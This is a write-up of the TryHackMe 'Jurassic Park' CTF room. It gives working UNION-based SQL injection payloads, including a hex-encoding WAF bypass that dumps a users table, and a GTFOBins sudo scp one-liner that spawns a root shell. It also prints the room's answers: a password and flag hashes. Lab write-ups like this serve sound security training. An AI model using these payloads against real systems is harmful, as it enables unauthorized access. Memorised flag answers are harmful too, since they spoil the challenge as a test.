---
tags:
  - CTF
  - TryHackMe
  - writeup
  - gtfobins
  - linux
  - privesc
  - scp
  - sqli
  - ssh
  - sudo
  - union-injection
  - waf-bypass
  - sqli-(union)
  - scp-sudo-privesc
  - flag-hunting
difficulty: Hard (listed) / Medium-Hard (actual)
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
---

# Jurassic Park — TryHackMe

## Room Info
- **Platform:** TryHackMe
- **Difficulty:** Hard (listed) / Medium-Hard (actual)
- **Category:** SQLi (UNION) / SSH / SCP Sudo Privesc / Flag Hunting
- **Link:** https://tryhackme.com/r/room/jurassicpark
- **Note:** Premium members only

---

## Summary

Jurassic Park-themed CTF focused on SQL injection with a character blacklist, followed by filesystem flag hunting and sudo SCP privilege escalation. The web shop at `/item.php?id=` is vulnerable to UNION-based SQLi, but common characters (`'`, `#`, `-`, `@`, `DROP`, `username`) are blocked. Using alternative syntax (no single quotes needed for numeric injection), you enumerate the `park` database, extract Dennis's password from the `users` table, and SSH in. Five flags are hidden across the filesystem: dennis's home, `/boot/grub/fonts/`, `.bash_history`, `.viminfo`, and `/root/`. Flag 4 is a troll (doesn't exist). Root is achieved via `sudo scp` using GTFOBins.

---

## Flags

| Question | Answer |
|----------|--------|
| SQL database name | `park` |
| Number of columns | `5` |
| System version | `Ubuntu 16.04` |
| Dennis's password | `ih8dinos` |
| Flag 1 | `b89f2d69c56b9981ac92dd267f` |
| Flag 2 | `96ccd6b429be8c9a4b501c7a0b117b0a` |
| Flag 3 | `b4973bbc9053807856ec815db25fb3f1` |
| Flag 4 | There is no fourth flag. |
| Flag 5 | `2a7074e491fcacc7eeba97808dc5e2ec` |

---

## Enumeration

### Port Scan

```
22/tcp  open  ssh   OpenSSH 7.2p2 Ubuntu 4ubuntu2.6
80/tcp  open  http  Apache httpd 2.4.18 (Ubuntu)
```

### Web Enumeration

The landing page links to `/shop.php`. Clicking packages navigates to `/item.php?id=1` through `?id=5`.

```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt -x php
```

```
/assets         (Status: 301)
/delete         (Status: 200)  — reminder to change MySQL password
/item.php       (Status: 200)  — shop item pages (SQLi target)
/shop.php       (Status: 200)  — shop listing
```

### IDOR Enumeration

Cycling through `?id=1` to `?id=5` reveals package pages. `?id=5` is a "Development Package" with a message:

```
Dennis, why have you blocked these characters: ' # DROP - username @ ----
Is this our WAF now?
```

This reveals the blacklisted characters and confirms SQLi is the intended vector.

> [!note] IDOR Reveals WAF Rules
> Cycling through all `?id=` values exposed a development message listing every blocked character. Always enumerate all valid IDs -- developer notes often leak security configuration.

---

## Exploitation -- UNION-Based SQL Injection

### Blocked Characters

```
'  #  DROP  -  username  @
```

Single quotes, comments, and common SQLi keywords are filtered. However, UNION, SELECT, and numeric injection still work because the `id` parameter is numeric (no quotes needed to break out).

### Column Count Discovery

```
/item.php?id=5 order by 5    — works
/item.php?id=5 order by 6    — error
```

The table has **5 columns**.

### UNION SELECT -- Identifying Output Columns

```
/item.php?id=5 UNION SELECT 1,2,3,4,5
```

Columns 2, 4, and 5 display on the page (package name, description, sold count).

### Database Name

```
/item.php?id=5 UNION SELECT 1,database(),3,4,5
```

Database: **park**

### System Version

```
/item.php?id=5 UNION SELECT 1,version(),3,4,5
```

Version: `5.7.25-0ubuntu0.16.04.2` → **Ubuntu 16.04**

### Table Enumeration

```
/item.php?id=5 UNION SELECT 1,2,3,group_concat(table_name),5 FROM information_schema.tables WHERE table_schema=database()
```

Tables: `items`, `users`

### Column Enumeration (users table)

```
/item.php?id=5 UNION SELECT 1,2,3,group_concat(column_name),5 FROM information_schema.columns WHERE table_name=0x7573657273
```

> [!tip] Hex Encoding for Table Names
> Since single quotes are blocked, use hex encoding for string literals: `users` = `0x7573657273`. This bypasses the WAF while still providing the string value to MySQL.

Columns: `id`, `username`, `password`

### Password Extraction

```
/item.php?id=5 UNION SELECT 1,password,3,4,5 FROM users
```

Password: **ih8dinos** (for user dennis)

---

## SSH Access + Flag Hunting

### SSH as Dennis

```bash
ssh dennis@<TARGET_IP>
# Password: ih8dinos
```

### Flag 1 -- Dennis's Home Directory

```bash
cat ~/flag1.txt
# b89f2d69c56b9981ac92dd267f
```

### Flag 2 -- /boot/grub/fonts/

The `.viminfo` file in `/home/ubuntu/` reveals file paths including `/boot/grub/fonts/flagTwo.txt`:

```bash
cat /home/ubuntu/.viminfo
# Shows references to flagTwo.txt and other files

cat /boot/grub/fonts/flagTwo.txt
# 96ccd6b429be8c9a4b501c7a0b117b0a
```

### Flag 3 -- .bash_history

```bash
cat ~/.bash_history
# Flag3:b4973bbc9053807856ec815db25fb3f1
# Also contains extensive scp commands revealing flag5.txt location in /root/
```

### Flag 4 -- Doesn't Exist

The `.viminfo` references `/tmp/flagFour.txt` but this is a troll. There is no fourth flag. The room confirms this.

### Flag 5 -- Root Directory (requires privesc)

Location: `/root/flag5.txt` (visible from `.bash_history` scp attempts)

---

## Privilege Escalation -- Sudo SCP → Root

### Sudo Check

```bash
sudo -l
# (ALL) NOPASSWD: /usr/bin/scp
```

Dennis can run `scp` as root without a password.

### GTFOBins SCP Exploit

From [GTFOBins](https://gtfobins.github.io/gtfobins/scp/):

```bash
TF=$(mktemp)
echo 'sh 0<&2 1>&2' > $TF
chmod +x $TF
sudo scp -S $TF x y:
```

This works because the `-S` flag specifies a custom SSH program. The "SSH program" is actually a shell script that spawns `sh` as root.

```
root@ip:~# id
uid=0(root) gid=0(root) groups=0(root)
```

### Flag 5

```bash
cat /root/flag5.txt
# 2a7074e491fcacc7eeba97808dc5e2ec
```

> [!note] Alternative: Direct SCP Copy
> Instead of escalating to root, you can use sudo scp to copy the flag locally:
> `sudo scp /root/flag5.txt /home/dennis/` then `cat /home/dennis/flag5.txt`

---

## Flag Location Summary

| Flag | Location | Method |
|------|----------|--------|
| Flag 1 | `/home/dennis/flag1.txt` | Direct read after SSH |
| Flag 2 | `/boot/grub/fonts/flagTwo.txt` | Path discovered in `/home/ubuntu/.viminfo` |
| Flag 3 | `/home/dennis/.bash_history` | Inline in history as `Flag3:<hash>` |
| Flag 4 | Does not exist | Referenced in `.viminfo` as `/tmp/flagFour.txt` (troll) |
| Flag 5 | `/root/flag5.txt` | Requires root via sudo scp GTFOBins |

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| SQLMap | Single quote is blocked, SQLMap's default payloads fail |
| `' OR 1=1` classic injection | Single quote is blacklisted |
| `/delete` endpoint | Just a reminder page, no functionality |
| Flag 4 in `/tmp/` | Troll, file doesn't exist |
| SSH username enumeration via OpenSSH | Version not vulnerable enough to be useful |

---

## Bad Habits This Room Catches

> [!danger] **Cycle Through All `?id=` Values — Don't Stop at the First**
> `?id=5` contains a developer message listing every blocked WAF character. If you only test `?id=1` through `?id=3` and start injecting, you'll waste time guessing what's filtered. Always enumerate the full range of valid IDs — developer notes, debug messages, and internal documentation frequently live at higher ID values. This applies to any parameter that accepts sequential values.

> [!danger] **`cat ~/.bash_history` and `cat ~/.viminfo` — Read Shell History Files for Every User**
> Flag 3 is literally embedded in `.bash_history` as `Flag3:<hash>`. The `.viminfo` file in `/home/ubuntu/` reveals the paths to Flag 2 (`/boot/grub/fonts/flagTwo.txt`) and the troll Flag 4. Beginners search the filesystem with `find` but skip the history files that tell you exactly where to look. These files record every command run and every file edited — they're a roadmap of the system's past activity.

> [!danger] **`sudo -l` — Always Check, Then Cross-Reference with GTFOBins**
> Dennis has `sudo scp` with NOPASSWD. If you don't run `sudo -l`, you miss the root path entirely. And if you check `sudo -l` but don't know GTFOBins, you might not realize `scp -S` can spawn a root shell. Build the habit: `sudo -l` output goes straight to GTFOBins for every binary listed. The `-S` flag trick for scp is not intuitive but it's documented.

---

## Don't Walk Into This

> [!warning] **Running SQLMap Against a WAF Without Testing Manually First**
> SQLMap's default payloads use single quotes, comments (`--`), and other characters that are blacklisted on this box. It will fail, and you'll waste time tweaking tamper scripts. The instinct is "SQLi target → SQLMap." But manual testing with `ORDER BY` and `UNION SELECT` (which don't require quotes for numeric injection) works immediately. Always test the injection point manually to understand the constraints before automating.

> [!warning] **Searching for Flag 4 When the Room Says It Doesn't Exist**
> The `.viminfo` references `/tmp/flagFour.txt`, and the instinct is to search for it — maybe it's hidden, maybe the permissions are wrong, maybe it's in a different location. It's a deliberate troll. The room answer is literally "There is no fourth flag." After reasonable enumeration (check the path, search with `find`), accept the answer and move on. Time spent hunting a nonexistent flag is time not spent on the actual privesc.

> [!warning] **Attempting Kernel Exploits Before Exhausting Sudo/SUID/Cron/Caps**
> Ubuntu 16.04 has known kernel exploits, and the instinct on an older system is to go straight for DirtyCow or similar. But kernel exploits are unreliable, can crash the box (forcing a reset and re-doing the SQLi), and are unnecessary when `sudo scp` gives you a clean root shell. Always exhaust the quiet privesc vectors (sudo, SUID, cron, capabilities, group memberships) before reaching for kernel exploits.

---

## Key Lessons

> [!tip] Hex Encoding to Bypass Quote Filters
> When single quotes are blocked in SQLi, use hex encoding for string literals: `'users'` becomes `0x7573657273`. MySQL interprets hex strings natively. This is a critical technique for WAF bypass.

> [!tip] Numeric Injection Doesn't Need Quotes
> When the injectable parameter is numeric (`?id=5`), you don't need single quotes to break out of the query. Just append your UNION directly: `?id=5 UNION SELECT 1,2,3,4,5`. The WAF blocking `'` is irrelevant for numeric contexts.

> [!tip] .viminfo and .bash_history Are Gold
> These files record file paths, commands, and sometimes credentials. In CTFs, they're frequently used to hide flags or provide breadcrumbs to the next step. Always check both in every user's home directory.

> [!tip] Sudo SCP to Root Shell via GTFOBins
> `sudo scp` with NOPASSWD is exploitable via the `-S` flag (custom SSH program). The GTFOBins entry provides a one-liner that spawns a root shell. This also works for direct file exfiltration without full escalation.

> [!warning] Not Every Flag Exists
> Flag 4 is a deliberate troll. In CTFs, if a flag slot says "there is no flag," take it at face value after reasonable enumeration. Don't waste time hunting for something that isn't there.

---


---

## Lessons Learned

**Rabbit holes are part of the process** — documenting what didn't work is as valuable as what did.

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

**SQL injection** — parameterized queries prevent injection. Always test input fields for SQLi.

## Tools Used

- `nmap`, `gobuster`/`dirsearch`
- `curl` (manual SQLi via URL)
- Burp Suite (optional, for cleaner SQLi testing)
- `ssh`, `scp`
- GTFOBins (scp privesc reference)

---

## Tags

#ctf #thm #tryhackme #sqli #union-injection #ssh #scp #sudo #gtfobins #privesc #linux #waf-bypass

---

*TryHackMe — Jurassic Park | Pwned*
